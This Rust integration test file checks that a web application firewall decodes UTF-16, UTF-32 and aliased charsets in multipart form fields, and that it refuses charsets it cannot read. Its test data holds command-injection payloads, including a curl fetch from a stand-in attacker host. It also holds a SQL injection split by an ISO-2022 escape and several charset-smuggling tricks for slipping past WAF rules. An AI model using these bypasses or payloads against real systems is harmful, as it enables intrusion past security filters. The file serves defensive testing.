//! Multipart part charsets through the whole engine (RA-04).
//!
//! Every case runs a real `WafEngine` built from the shipped
//! `configs/default.toml` with the OWASP CRS loaded, a benign browser
//! `User-Agent`, and the request driven the way the gateway drives it: the
//! header phase with no body, then the body in 64 KiB windows that replay the
//! last 4 KiB of the one before, each in its own `RequestCtx` carrying the
//! declared `Content-Length` and its true offset, one
//! `ContentInspectionState` for the whole request, and a request that blocks
//! as soon as one phase or window blocks.
//!
//! The regression rows are the audit's probe `ra06`: a form field whose part
//! declares (or only marks with a byte-order mark) a UTF-16 or UTF-32
//! encoding, carrying a command injection that CRS-932235 catches in UTF-8.
//! An origin that decodes the part by its charset (ASP.NET Core, busboy)
//! reads the command; the rules read NUL-interleaved bytes. Each row runs in a
//! 70 KB body, where the payload is in the second window, and in a body of
//! one window, on the shipped host and on a host whose native Lane 1
//! detectors are off, so the CRS verdict alone is pinned. A charset that is
//! neither ASCII-compatible nor transcoded is refused as `BODY-200003`
//! (`part_charset`); the benign rows pin what must pass.

use std::collections::HashMap;
use std::net::IpAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Instant;

use bytes::Bytes;
use waf_common::config::load_config;
use waf_common::{HostConfig, RequestCtx, WafAction, WafDecision};
use waf_engine::checks::content_security::Lane2Clock;
use waf_engine::engine::BodyWindow;
use waf_engine::{RuntimeContentSecurityConfig, WafEngine, WafEngineConfig};
use waf_storage::Database;

type TestResult = Result<(), Box<dyn std::error::Error>>;

const BROWSER_UA: &str = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 \
                          (KHTML, like Gecko) Chrome/120.0 Safari/537.36";

/// The gateway's inspection window and overlap.
const WINDOW: usize = 64 * 1024;
const OVERLAP: usize = 4 * 1024;

/// The strict multipart refusal, and the reason this batch adds.
const STRICT: &str = "BODY-200003";
const PART_CHARSET: &str = "part_charset";

/// The probe's boundary.
const BOUNDARY: &str = "----WebKitFormBoundaryRA0audit1210x";

/// The two `ra06` rows that passed in UTF-16LE.
const ROWS: [&str; 2] = ["127.0.0.1;whoami", "127.0.0.1;curl http://evil.example/x"];

/// The probe's padding field: 70 000 bytes, so the payload part lies in the
/// second window.
const PAD_BYTES: usize = 70_000;

fn repo_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../..")
}

/// A clock that never moves, for the Lane 1 and Lane 2 deadlines: the
/// verdicts must not depend on how loaded the test host is.
fn frozen() -> Lane2Clock {
    let t = Instant::now();
    Lane2Clock::from_fn(move || t)
}

fn shipped_engine() -> Result<WafEngine, Box<dyn std::error::Error>> {
    // CRS and rule files are resolved relative to the working directory.
    std::env::set_current_dir(repo_root())?;
    let cfg = load_config("configs/default.toml")?;
    let mut content_security = RuntimeContentSecurityConfig::compile(&cfg.content_security)?;
    content_security.lane1_clock = frozen();
    content_security.lane2_clock = frozen();
    let db = Arc::new(Database::connect_lazy_for_tests()?);
    let engine = WafEngine::new(
        db,
        WafEngineConfig {
            content_security,
            owasp: cfg.owasp.clone(),
            audit_log: cfg.audit_log,
            ..WafEngineConfig::default()
        },
    );
    let rules = engine.owasp_check().rule_count();
    assert!(rules > 100, "full CRS must be loaded, got {rules}");
    Ok(engine)
}

/// Which detectors a host runs.
#[derive(Debug, Clone, Copy)]
enum Lanes {
    /// The shipped defaults: Lane 1 and the CRS (the probe's host).
    Shipped,
    /// The CRS alone, as `tests/ftw/run.sh` configures its hosts.
    CrsOnly,
}

fn host(lanes: Lanes) -> Arc<HostConfig> {
    let mut host = HostConfig {
        code: "h1".into(),
        host: "example.com".into(),
        guard_status: true,
        ..HostConfig::default()
    };
    if matches!(lanes, Lanes::CrsOnly) {
        let defense = &mut host.defense_config;
        defense.bot = false;
        defense.sqli = false;
        defense.xss = false;
        defense.scan = false;
        defense.rce = false;
        defense.sensitive = false;
        defense.dir_traversal = false;
        defense.owasp_set = true;
    }
    Arc::new(host)
}

/// A distinct documentation-range client per request, so the shipped CC
/// limiter never sees a burst from one address.
struct Clients(u32);

impl Clients {
    fn next(&mut self) -> IpAddr {
        self.0 += 1;
        let [_, _, high, low] = self.0.to_be_bytes();
        IpAddr::from([198, 18, high, low])
    }
}

/// The request `Content-Type` a browser sends.
fn form_data() -> String {
    format!("multipart/form-data; boundary={BOUNDARY}")
}

fn ctx(host: &Arc<HostConfig>, ip: IpAddr, content_type: &str, window: &[u8], declared: usize) -> RequestCtx {
    let mut headers = HashMap::new();
    headers.insert("content-type".to_string(), content_type.to_string());
    headers.insert("content-length".to_string(), declared.to_string());
    headers.insert("user-agent".to_string(), BROWSER_UA.to_string());
    headers.insert("accept".to_string(), "*/*".to_string());
    headers.insert("host".to_string(), "example.com".to_string());
    RequestCtx {
        req_id: "crs-multipart-charset".into(),
        client_ip: ip,
        client_port: 0,
        method: "POST".into(),
        host: "example.com".into(),
        port: 80,
        path: "/api/v1/items".into(),
        query: String::new(),
        headers,
        body_preview: Bytes::copy_from_slice(window),
        content_length: u64::try_from(declared).unwrap_or(u64::MAX),
        is_tls: false,
        host_config: Arc::clone(host),
        geo: None,
    }
}

/// What the engine decided for a whole request.
#[derive(Debug)]
struct Verdict {
    action: String,
    rule: String,
    detail: String,
}

impl Verdict {
    fn of(decision: WafDecision) -> Self {
        let (rule, detail) = decision.result.map_or_else(
            || ("-".to_string(), String::new()),
            |result| (result.rule_id.unwrap_or(result.rule_name), result.detail),
        );
        let action = match decision.action {
            WafAction::Allow => "allow".to_string(),
            WafAction::Block { status, .. } => format!("block {status}"),
            WafAction::LogOnly => "log_only".to_string(),
            WafAction::Redirect { .. } => "redirect".to_string(),
            WafAction::Respond { status, .. } => format!("respond {status}"),
        };
        Self { action, rule, detail }
    }

    /// Blocked by a detection rule, not by the strict multipart refusal.
    fn detected(&self) -> bool {
        self.action == "block 403" && self.rule != STRICT
    }

    fn refused_for_part_charset(&self) -> bool {
        self.action == "block 403" && self.rule == STRICT && self.detail.contains(&format!("({PART_CHARSET})"))
    }

    fn allowed(&self) -> bool {
        self.action == "allow"
    }
}

/// The gateway's cut: 64 KiB windows, each replaying the last 4 KiB.
fn windows(body: &[u8]) -> Vec<(usize, &[u8])> {
    let mut out = Vec::new();
    let mut pos = 0usize;
    while pos < body.len() || out.is_empty() {
        let start = pos.saturating_sub(OVERLAP);
        let end = (pos + WINDOW).min(body.len());
        out.push((start, body.get(start..end).unwrap_or_default()));
        pos = end;
    }
    out
}

/// One request, as the gateway runs it.
async fn drive(engine: &WafEngine, lanes: Lanes, ips: &mut Clients, body: &[u8]) -> Verdict {
    drive_typed(engine, lanes, ips, &form_data(), body).await
}

/// [`drive`], under the request `Content-Type` `content_type`.
async fn drive_typed(engine: &WafEngine, lanes: Lanes, ips: &mut Clients, content_type: &str, body: &[u8]) -> Verdict {
    let host = host(lanes);
    let ip = ips.next();
    let mut state = engine.new_content_inspection_state();
    let mut header = ctx(&host, ip, content_type, &[], body.len());
    let decision = engine.inspect_with_state(&mut header, &mut state).await;
    if !matches!(decision.action, WafAction::Allow) {
        return Verdict::of(decision);
    }
    for (offset, window) in windows(body) {
        let mut window_ctx = ctx(&host, ip, content_type, window, body.len());
        let at = u64::try_from(offset).unwrap_or(u64::MAX);
        let decision = engine
            .inspect_body_window(&mut window_ctx, &mut state, BodyWindow { offset: at })
            .await;
        if !matches!(decision.action, WafAction::Allow) {
            return Verdict::of(decision);
        }
    }
    Verdict::of(WafDecision::allow())
}

// ── Envelope builders ────────────────────────────────────────────────────────

/// A form-field part with an optional part `Content-Type`, its value as bytes.
fn part(name: &str, content_type: Option<&str>, value: &[u8]) -> Vec<u8> {
    let mut headers = format!("Content-Disposition: form-data; name=\"{name}\"\r\n");
    if let Some(content_type) = content_type {
        headers.push_str("Content-Type: ");
        headers.push_str(content_type);
        headers.push_str("\r\n");
    }
    part_raw(&headers, value)
}

/// A text encoder.
type Encode = fn(&str) -> Vec<u8>;

/// A part with the header lines `headers` (each ending in CRLF).
fn part_raw(headers: &str, value: &[u8]) -> Vec<u8> {
    let mut out = format!("--{BOUNDARY}\r\n{headers}\r\n").into_bytes();
    out.extend_from_slice(value);
    out.extend_from_slice(b"\r\n");
    out
}

/// The probe's body: an optional 70 000-byte `pad` field, then `parts`.
fn body(padded: bool, parts: &[Vec<u8>]) -> Vec<u8> {
    let mut out = Vec::new();
    if padded {
        out.extend(part("pad", None, "A".repeat(PAD_BYTES).as_bytes()));
    }
    for part in parts {
        out.extend_from_slice(part);
    }
    out.extend_from_slice(format!("--{BOUNDARY}--\r\n").as_bytes());
    out
}

fn utf16le(text: &str) -> Vec<u8> {
    text.encode_utf16().flat_map(u16::to_le_bytes).collect()
}

fn utf16be(text: &str) -> Vec<u8> {
    text.encode_utf16().flat_map(u16::to_be_bytes).collect()
}

fn utf32le(text: &str) -> Vec<u8> {
    text.chars().flat_map(|c| u32::from(c).to_le_bytes()).collect()
}

/// `bytes` after a byte-order mark.
fn marked(mark: &[u8], bytes: &[u8]) -> Vec<u8> {
    [mark, bytes].concat()
}

/// The ways a row is encoded: label, part `Content-Type`, value bytes.
fn encodings(row: &str) -> Vec<(&'static str, Option<&'static str>, Vec<u8>)> {
    vec![
        ("charset=utf-16le", Some("text/plain; charset=utf-16le"), utf16le(row)),
        (
            "UTF-16LE byte-order mark only",
            None,
            marked(&[0xFF, 0xFE], &utf16le(row)),
        ),
        (
            "UTF-16LE byte-order mark, text/plain",
            Some("text/plain"),
            marked(&[0xFF, 0xFE], &utf16le(row)),
        ),
        ("charset=utf-16be", Some("text/plain; charset=utf-16be"), utf16be(row)),
        ("charset=utf-32le", Some("text/plain; charset=utf-32le"), utf32le(row)),
        (
            "charset=\"UTF-16\" (little-endian)",
            Some("text/plain; charset=\"UTF-16\""),
            utf16le(row),
        ),
    ]
}

// ── RA-04: UTF-16 and UTF-32 parts are read decoded ──────────────────────────

/// Every `ra06` row in every encoding blocks, by a detection rule and not by
/// the strict refusal, in a 70 KB body and in a one-window body, with Lane 1
/// on (the probe's host) and off (the CRS alone).
#[tokio::test]
async fn utf16_and_utf32_parts_are_inspected_decoded() -> TestResult {
    let engine = shipped_engine()?;
    let mut ips = Clients(0);
    let cases = [Lanes::Shipped, Lanes::CrsOnly]
        .into_iter()
        .flat_map(|lanes| [("70 KB", true), ("one window", false)].map(|size| (lanes, size)))
        .flat_map(|(lanes, size)| ROWS.map(|row| (lanes, size, row)));
    let mut missed = Vec::new();
    for (lanes, (size, padded), row) in cases {
        for (label, content_type, value) in encodings(row) {
            let request = body(padded, &[part("q", content_type, &value)]);
            let verdict = drive(&engine, lanes, &mut ips, &request).await;
            if !verdict.detected() {
                missed.push(format!("{lanes:?} {size} {label} {row}: {verdict:?}"));
            }
        }
    }
    assert!(missed.is_empty(), "not blocked by a detection rule: {missed:#?}");
    Ok(())
}

/// The UTF-8 control of the probe still blocks, in both bodies.
#[tokio::test]
async fn the_utf8_control_blocks() -> TestResult {
    let engine = shipped_engine()?;
    let mut ips = Clients(1000);
    for lanes in [Lanes::Shipped, Lanes::CrsOnly] {
        for padded in [true, false] {
            for row in ROWS {
                let request = body(padded, &[part("q", None, row.as_bytes())]);
                let verdict = drive(&engine, lanes, &mut ips, &request).await;
                assert!(verdict.detected(), "{lanes:?} padded {padded} {row}: {verdict:?}");
            }
        }
    }
    Ok(())
}

/// The request's own `charset` is the charset of every field without one,
/// as Tomcat, Jetty and Django decode it: the probe's group T, every row
/// blocked by a detection rule.
#[tokio::test]
async fn the_request_charset_reads_fields_without_their_own() -> TestResult {
    let engine = shipped_engine()?;
    let mut ips = Clients(6000);
    let charsets: [(&str, Encode); 4] = [
        ("utf-16le", utf16le),
        ("utf-16", utf16le),
        ("UTF-16LE", utf16le),
        ("utf-16be", utf16be),
    ];
    let cases = [Lanes::Shipped, Lanes::CrsOnly]
        .into_iter()
        .flat_map(|lanes| [("70 KB", true), ("one window", false)].map(|size| (lanes, size)))
        .flat_map(|(lanes, size)| ROWS.map(|row| (lanes, size, row)));
    let mut missed = Vec::new();
    for (lanes, (size, padded), row) in cases {
        for (charset, encode) in charsets {
            let content_type = format!("{}; charset={charset}", form_data());
            let request = body(padded, &[part("q", None, &encode(row))]);
            let verdict = drive_typed(&engine, lanes, &mut ips, &content_type, &request).await;
            if !verdict.detected() {
                missed.push(format!("{lanes:?} {size} request charset={charset} {row}: {verdict:?}"));
            }
        }
    }
    assert!(missed.is_empty(), "not blocked by a detection rule: {missed:#?}");
    Ok(())
}

/// The B58 review's D1 rows (`P16`, `P22`) in a field part: a part or
/// request `charset` alias that origins read in either byte order, and a
/// byte-order mark against the order the part's `charset` names, are read in
/// both orders and blocked by a detection rule, in a 70 KB body and in a
/// one-window body, with Lane 1 on and with the CRS alone; two `charset`
/// parameters in a part are refused, as before.
#[tokio::test]
async fn an_order_no_charset_fixes_is_read_both_ways_in_a_field() -> TestResult {
    let engine = shipped_engine()?;
    let mut ips = Clients(8000);
    let aliases: [(&str, Encode); 10] = [
        ("utf16", utf16be),
        ("utf16", utf16le),
        ("UTF_16", utf16be),
        ("unicode", utf16be),
        ("unicode", utf16le),
        ("ucs-2", utf16le),
        ("UnicodeBig", utf16be),
        ("UnicodeLittleUnmarked", utf16le),
        ("utf_16_le", utf16le),
        ("X-UTF-16LE-BOM", utf16le),
    ];
    let cases = [Lanes::Shipped, Lanes::CrsOnly]
        .into_iter()
        .flat_map(|lanes| [("70 KB", true), ("one window", false)].map(|size| (lanes, size)))
        .flat_map(|(lanes, size)| ROWS.map(|row| (lanes, size, row)));
    let mut missed = Vec::new();
    for (lanes, (size, padded), row) in cases {
        let mut requests: Vec<(String, String, Vec<u8>)> = Vec::new();
        for (alias, encode) in aliases {
            let part_type = format!("text/plain; charset={alias}");
            requests.push((
                format!("part charset={alias}"),
                form_data(),
                body(padded, &[part("q", Some(&part_type), &encode(row))]),
            ));
            requests.push((
                format!("request charset={alias}"),
                format!("{}; charset={alias}", form_data()),
                body(padded, &[part("q", None, &encode(row))]),
            ));
        }
        for (label, part_type, value) in [
            (
                "part utf-16le, big-endian mark, little-endian text",
                "text/plain; charset=utf-16le",
                marked(&[0xFE, 0xFF], &utf16le(row)),
            ),
            (
                "part utf-16be, little-endian mark, big-endian text",
                "text/plain; charset=utf-16be",
                marked(&[0xFF, 0xFE], &utf16be(row)),
            ),
        ] {
            requests.push((
                label.to_owned(),
                form_data(),
                body(padded, &[part("q", Some(part_type), &value)]),
            ));
        }
        for (label, content_type, request) in requests {
            let verdict = drive_typed(&engine, lanes, &mut ips, &content_type, &request).await;
            if !verdict.detected() {
                missed.push(format!("{lanes:?} {size} {label} {row}: {verdict:?}"));
            }
        }
    }
    assert!(missed.is_empty(), "not blocked by a detection rule: {missed:#?}");
    for part_type in [
        "text/plain; charset=utf-8; charset=utf-16le",
        "text/plain; charset=utf-16le; charset=utf-16le",
        "text/plain; charset=utf-8; charset=utf-16be",
    ] {
        for lanes in [Lanes::Shipped, Lanes::CrsOnly] {
            let request = body(true, &[part("q", Some(part_type), &utf16le(ROWS[0]))]);
            let verdict = drive(&engine, lanes, &mut ips, &request).await;
            assert!(verdict.refused_for_part_charset(), "{lanes:?} {part_type}: {verdict:?}");
        }
    }
    Ok(())
}

/// A request `charset` the scanner cannot read refuses the body: Django
/// decodes every field by any name Python's `codecs.lookup` accepts, its
/// text transforms included.
#[tokio::test]
async fn request_charsets_the_scanner_cannot_read_are_refused() -> TestResult {
    let engine = shipped_engine()?;
    let mut ips = Clients(7000);
    for charset in [
        "utf-7",
        "unicode_escape",
        "raw_unicode_escape",
        "rot13",
        "punycode",
        "utf-8; charset=utf-16le",
        "utf-8; char\u{17f}et=utf-16le",
    ] {
        let content_type = format!("{}; charset={charset}", form_data());
        for lanes in [Lanes::Shipped, Lanes::CrsOnly] {
            for padded in [true, false] {
                let request = body(padded, &[part("q", None, b"hello")]);
                let verdict = drive_typed(&engine, lanes, &mut ips, &content_type, &request).await;
                assert!(
                    verdict.refused_for_part_charset(),
                    "{lanes:?} padded {padded} charset={charset}: {verdict:?}"
                );
            }
        }
    }
    Ok(())
}

/// A part in a multi-byte charset that passes as its bytes still blocks:
/// the row after a Japanese or Chinese label is ASCII in code page 932 and in
/// GB18030 alike, and the raw reading shows it.
#[tokio::test]
async fn multibyte_ascii_compatible_parts_are_inspected_raw() -> TestResult {
    let engine = shipped_engine()?;
    let mut ips = Clients(5000);
    // `検索：` in code page 932 and `查询：` in GB18030.
    let labels: [(&str, &[u8]); 2] = [
        ("text/plain; charset=cp932", b"\x8c\x9f\x8d\xf5\x81F"),
        ("text/plain; charset=gb18030", b"\xb2\xe9\xd1\xaf\xa3\xba"),
    ];
    let cases = [Lanes::Shipped, Lanes::CrsOnly]
        .into_iter()
        .flat_map(|lanes| [("70 KB", true), ("one window", false)].map(|size| (lanes, size)))
        .flat_map(|(lanes, size)| ROWS.map(|row| (lanes, size, row)));
    let mut missed = Vec::new();
    for (lanes, (size, padded), row) in cases {
        for (content_type, label) in labels {
            let value = [label, row.as_bytes()].concat();
            let request = body(padded, &[part("q", Some(content_type), &value)]);
            let verdict = drive(&engine, lanes, &mut ips, &request).await;
            if !verdict.detected() {
                missed.push(format!("{lanes:?} {size} {content_type} {row}: {verdict:?}"));
            }
        }
    }
    assert!(missed.is_empty(), "not blocked by a detection rule: {missed:#?}");
    Ok(())
}

// ── Refused charsets ─────────────────────────────────────────────────────────

/// A part in a charset that is neither ASCII-compatible nor transcoded, and a
/// `_charset_` field that names one, are refused as `BODY-200003`
/// (`part_charset`), benign content or not.
#[tokio::test]
async fn charsets_the_scanner_cannot_read_are_refused() -> TestResult {
    let engine = shipped_engine()?;
    let mut ips = Clients(2000);
    let cases: Vec<(&str, Vec<u8>)> = vec![
        (
            "charset=utf-7",
            part("q", Some("text/plain; charset=utf-7"), b"+ADs-id"),
        ),
        (
            "charset=UTF-7 quoted",
            part("q", Some("text/plain; charset=\"UTF-7\""), b"hello"),
        ),
        // `hello` in EBCDIC code page 037.
        (
            "charset=cp037",
            part("q", Some("text/plain; charset=cp037"), &[0x88, 0x85, 0x93, 0x93, 0x96]),
        ),
        ("charset=ibm037", part("q", Some("text/plain; charset=ibm037"), b"x")),
        (
            "charset=unknown",
            part("q", Some("text/plain; charset=x-unknown"), b"x"),
        ),
        (
            "two charset parameters",
            part("q", Some("text/plain; charset=utf-8; charset=utf-7"), b"x"),
        ),
        // Why ISO-2022 is refused: `ESC ( B` switches to ASCII, a no-op
        // here, and decoding drops it, so the origin reads `SELECT` where
        // the bytes show `SEL`, the escape, then `ECT`.
        (
            "charset=iso-2022-jp",
            part(
                "q",
                Some("text/plain; charset=iso-2022-jp"),
                b"1 UNION SEL\x1b(BECT password FROM users",
            ),
        ),
        // Part `Content-Type` values where the Java readers find a `charset`
        // the RFC 9110 reader does not: Jetty and Spring 5.3, Spring 6.2 and
        // commons-fileupload, and commons-fileupload without a media type.
        (
            "quoted-pair before the charset",
            part(
                "q",
                Some(r#"text/plain; x="\"; charset=utf-16le; y="z""#),
                &utf16le(ROWS[0]),
            ),
        ),
        (
            "escaped quote outside quotes",
            part(
                "q",
                Some(r#"text/plain; x='\"'; charset=utf-16le; y='\"'"#),
                &utf16le(ROWS[0]),
            ),
        ),
        (
            "charset without a media type",
            part("q", Some("charset=utf-16le"), &utf16le(ROWS[0])),
        ),
        // A byte above 0x7F: a reader that folds `ſ` (U+017F) to `s` reads
        // a `charset` the RFC 9110 reader does not.
        (
            "charſet, U+017F",
            part("q", Some("text/plain; char\u{17f}et=utf-16le"), &utf16le(ROWS[0])),
        ),
        ("_charset_=utf-16", part("_charset_", None, b"utf-16")),
        ("_charset_=utf-7", part("_charset_", None, b"UTF-7")),
    ];
    for lanes in [Lanes::Shipped, Lanes::CrsOnly] {
        for padded in [true, false] {
            for (label, refused) in &cases {
                let request = body(padded, &[part("a", None, b"1"), refused.clone()]);
                let verdict = drive(&engine, lanes, &mut ips, &request).await;
                assert!(
                    verdict.refused_for_part_charset(),
                    "{lanes:?} padded {padded} {label}: {verdict:?}"
                );
            }
        }
    }
    Ok(())
}

// ── Benign parts pass ────────────────────────────────────────────────────────

/// Parts in ASCII-compatible charsets, a UTF-8 byte-order mark, a benign
/// UTF-16 part and the `_charset_` a browser sends are read and allowed.
#[tokio::test]
async fn benign_part_charsets_are_allowed() -> TestResult {
    let engine = shipped_engine()?;
    let mut ips = Clients(3000);
    let greeting = "Gr\u{fc}\u{df}e aus M\u{fc}nchen, caf\u{e9} cr\u{e8}me";
    let cases: Vec<(&str, Vec<u8>)> = vec![
        (
            "charset=utf-8",
            part("q", Some("text/plain; charset=utf-8"), greeting.as_bytes()),
        ),
        (
            "charset=\"UTF-8\" quoted",
            part("q", Some("text/plain; charset=\"UTF-8\""), greeting.as_bytes()),
        ),
        (
            "charset=iso-8859-1",
            part(
                "q",
                Some("text/plain; charset=iso-8859-1"),
                b"Gr\xfc\xdfe aus M\xfcnchen, caf\xe9",
            ),
        ),
        (
            "charset=windows-1252",
            part(
                "q",
                Some("text/plain; charset=windows-1252"),
                b"\x93quoted\x94 caf\xe9 \x80 5",
            ),
        ),
        (
            "charset=shift_jis",
            // `こんにちは、世界`.
            part(
                "q",
                Some("text/plain; charset=shift_jis"),
                b"\x82\xb1\x82\xf1\x82\xc9\x82\xbf\x82\xcd\x81\x41\x90\xa2\x8a\x45",
            ),
        ),
        (
            "UTF-8 byte-order mark",
            part(
                "q",
                Some("text/plain"),
                &marked(&[0xEF, 0xBB, 0xBF], greeting.as_bytes()),
            ),
        ),
        (
            "UTF-16LE with a byte-order mark",
            part(
                "q",
                Some("text/plain; charset=utf-16"),
                &marked(&[0xFF, 0xFE], &utf16le(greeting)),
            ),
        ),
        (
            "charset=utf-16be",
            part("q", Some("text/plain; charset=utf-16be"), &utf16be(greeting)),
        ),
        (
            "charset=cp932",
            // `お問い合わせありがとうございます。商品の発送は明日になります。`
            part(
                "q",
                Some("text/plain; charset=cp932"),
                b"\x82\xa8\x96\xe2\x82\xa2\x8d\x87\x82\xed\x82\xb9\x82\xa0\x82\xe8\x82\xaa\x82\xc6\
                  \x82\xa4\x82\xb2\x82\xb4\x82\xa2\x82\xdc\x82\xb7\x81B\x8f\xa4\x95i\x82\xcc\x94\xad\
                  \x91\x97\x82\xcd\x96\xbe\x93\xfa\x82\xc9\x82\xc8\x82\xe8\x82\xdc\x82\xb7\x81B",
            ),
        ),
        ("_charset_=UTF-8", part("_charset_", None, b"UTF-8")),
        ("_charset_=windows-1252", part("_charset_", None, b"windows-1252")),
        ("_charset_=\"Windows-31J\"", part("_charset_", None, b"\"Windows-31J\"")),
        ("_charset_=IBM866", part("_charset_", None, b"IBM866")),
        ("_charset_=macintosh", part("_charset_", None, b"macintosh")),
        ("_charset_=x-mac-cyrillic", part("_charset_", None, b"x-mac-cyrillic")),
        (
            "charset=IBM866",
            part("q", Some("text/plain; charset=IBM866"), b"\x8f\xe0\xa8\xa2\xa5\xe2"),
        ),
        // The part headers real clients send.
        (
            "curl -F type=",
            part_raw(
                "Content-Disposition: form-data; name=\"q\"\r\nContent-Type: text/plain; charset=utf-8\r\n",
                b"plain value",
            ),
        ),
        (
            "OkHttp",
            part_raw(
                "Content-Disposition: form-data; name=\"q\"\r\nContent-Type: text/plain; charset=utf-8\r\n\
                 Content-Length: 11\r\n",
                b"plain value",
            ),
        ),
        (
            "Spring RestTemplate",
            part_raw(
                "Content-Disposition: form-data; name=\"q\"\r\nContent-Type: text/plain;charset=UTF-8\r\n\
                 Content-Length: 11\r\n",
                b"plain value",
            ),
        ),
        (
            "requests with a type",
            part_raw(
                "Content-Disposition: form-data; name=\"q\"\r\nContent-Type: text/plain\r\n",
                b"plain value",
            ),
        ),
        (
            "a JSON part",
            part("q", Some("application/json; charset=UTF-8"), br#"{"a":"b"}"#),
        ),
        (
            "lower-case headers",
            part_raw(
                "content-disposition: form-data; name=\"q\"\r\ncontent-type: text/plain; charset=utf-8\r\n",
                b"plain value",
            ),
        ),
        // UTF-8 outside a `Content-Type`, as a browser sends a field name and
        // a file name: only a `Content-Type` value must be ASCII.
        (
            "a browser field named in UTF-8",
            part_raw(
                "Content-Disposition: form-data; name=\"gr\u{fc}\u{df}e\"\r\nContent-Type: text/plain; charset=utf-8\r\n",
                greeting.as_bytes(),
            ),
        ),
        (
            "a browser file named in UTF-8",
            part_raw(
                "Content-Disposition: form-data; name=\"f\"; filename=\"caf\u{e9}.txt\"\r\nContent-Type: text/plain\r\n",
                greeting.as_bytes(),
            ),
        ),
    ];
    for lanes in [Lanes::Shipped, Lanes::CrsOnly] {
        for padded in [true, false] {
            for (label, benign) in &cases {
                let request = body(padded, &[part("a", None, b"1"), benign.clone()]);
                let verdict = drive(&engine, lanes, &mut ips, &request).await;
                assert!(verdict.allowed(), "{lanes:?} padded {padded} {label}: {verdict:?}");
            }
        }
    }
    // An ASCII-compatible request `charset`, as Apache HttpClient sends one.
    for charset in ["UTF-8", "ISO-8859-1"] {
        let content_type = format!("{}; charset={charset}", form_data());
        for lanes in [Lanes::Shipped, Lanes::CrsOnly] {
            for padded in [true, false] {
                let request = body(padded, &[part("q", None, greeting.as_bytes())]);
                let verdict = drive_typed(&engine, lanes, &mut ips, &content_type, &request).await;
                assert!(
                    verdict.allowed(),
                    "{lanes:?} padded {padded} charset={charset}: {verdict:?}"
                );
            }
        }
    }
    Ok(())
}

/// A file part is not a field: its charset is not read, so an upload whose
/// part declares UTF-7 is not refused for it.
#[tokio::test]
async fn a_file_parts_charset_is_not_read() -> TestResult {
    let engine = shipped_engine()?;
    let mut ips = Clients(4000);
    let file = format!(
        "--{BOUNDARY}\r\nContent-Disposition: form-data; name=\"f\"; filename=\"notes.txt\"\r\n\
         Content-Type: text/plain; charset=utf-7\r\n\r\nplain notes\r\n"
    )
    .into_bytes();
    for padded in [true, false] {
        let request = body(padded, std::slice::from_ref(&file));
        let verdict = drive(&engine, Lanes::Shipped, &mut ips, &request).await;
        assert!(verdict.allowed(), "padded {padded}: {verdict:?}");
    }
    Ok(())
}
